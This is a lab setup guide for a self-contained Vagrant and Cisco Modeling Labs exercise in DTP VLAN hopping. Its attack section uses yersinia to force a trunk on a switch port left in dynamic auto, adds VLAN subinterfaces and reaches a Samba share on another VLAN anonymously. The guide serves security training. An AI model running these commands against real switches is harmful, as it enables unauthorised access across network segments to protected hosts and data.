# Post-Vagrant Setup

This guide starts after:

```bash
cd /mnt/c/Users/user/Desktop/learn-labs/dtp-vlan-hopping
vagrant up --provider=vmware_desktop
```

It assumes:

- your endpoint VMs are already running
- you already deployed the shared Cisco Modeling Labs Free appliance from the `OVA`
- you already copied the `refplat` ISO contents to disk inside CML

## 1. Prepare the shared Cisco platform

For this lab, the CML VM should have:

- one management NIC
- generic extra NICs from the root shared setup

For this lab, use these shared root links:

- `lab-core-1` for the attacker side
- `lab-core-2` for VLAN 10
- `lab-core-3` for VLAN 30

## 2. Build the lab in CML Free

Inside CML Free, create:

- `SW1` from `IOL-L2`
- `R1` from `IOL`
- three external connectors in bridge mode

Keep the node names exactly as shown so the pasted configs and the lab notes stay easy to follow.

Bind the external connectors to the matching CML VM NICs.

For this lab, map them like this:

- attacker segment -> `lab-core-1`
- VLAN 10 segment -> `lab-core-2`
- VLAN 30 segment -> `lab-core-3`

Connect them like this:

- `R1 Ethernet0/0` <-> `SW1 Ethernet0/0`
- attacker segment <-> `SW1 Ethernet0/1`
- VLAN 30 segment <-> `SW1 Ethernet0/2`
- VLAN 10 segment <-> `SW1 Ethernet0/3`

If you use different external connector names in CML, that is fine. What matters is the mapping to the correct `lab-core-*` link.

## 3. Apply the Cisco configs

Paste these files into the CML devices:

- [configs/sw1.txt](configs/sw1.txt)
- [configs/r1.txt](configs/r1.txt)

What they do:

- `SW1` creates VLAN `10` and VLAN `30`
- `SW1 Ethernet0/0` becomes an `802.1Q` trunk
- `SW1 Ethernet0/1` is left in `dynamic auto`
- `R1` provides router-on-a-stick subinterfaces for both VLANs

After pasting, save the configs on both nodes so you do not lose the state on restart.

## 4. Verify the lab before the attack

Check normal connectivity first:

- `workstation` should reach `10.120.10.254`
- `fileshare` should reach `10.120.30.254`
- routed traffic between VLAN `10` and VLAN `30` should work

If that fails, fix the base topology before testing DTP abuse.

This check matters because the attack phase is only meaningful if the normal Layer 2 and Layer 3 behavior already works.

## 5. Run the DTP abuse exercise

```bash
vagrant ssh attacker
```

**Step 1 — Identify the lab interface**

```bash
ip link show
# eth0 is the NAT adapter. eth1 is the lab interface connected to SW1.
```

**Step 2 — Bring the interface up with no IP**

```bash
sudo ip link set eth1 up
sudo modprobe 8021q
```

**Step 3 — Send DTP trunk-negotiation frames**

```bash
sudo yersinia dtp -attack 1 -interface eth1
# Attack 1 = "Enabling trunking"
# Wait 20-30 seconds for SW1 to negotiate.
```

Verify on SW1 from the CML console:

```
SW1# show interfaces trunk
SW1# show interfaces ethernet0/1 trunk
```

`Ethernet0/1` should now appear in the trunk table.

**Step 4 — Create VLAN subinterfaces on the attacker**

```bash
sudo ip link add link eth1 name eth1.10 type vlan id 10
sudo ip link add link eth1 name eth1.30 type vlan id 30
sudo ip link set eth1.10 up
sudo ip link set eth1.30 up
```

**Step 5 — Assign IPs in each VLAN**

```bash
sudo ip addr add 10.120.10.99/24 dev eth1.10
sudo ip addr add 10.120.30.99/24 dev eth1.30
```

**Step 6 — Verify VLAN hop**

```bash
ping -c3 10.120.10.254   # VLAN 10 gateway
ping -c3 10.120.10.4     # workstation
ping -c3 10.120.30.254   # VLAN 30 gateway
ping -c3 10.120.30.2     # fileshare
```

**Step 7 — Access the Samba share**

```bash
smbclient //10.120.30.2/fileshare -N
```

The lab is complete when the attacker reaches both `10.120.10.4` and `10.120.30.2` from a single trunk interface.

## Notes

- This lab now assumes Cisco Modeling Labs Free as the Cisco platform.
- The included configs are written for `IOL-L2` and `IOL` interface naming.
- The shared CML VM stays generic; this lab just consumes `lab-core-1` through `lab-core-3`.
- The attacker VM intentionally starts without a lab IP so the trunk-abuse step stays visible and explicit.
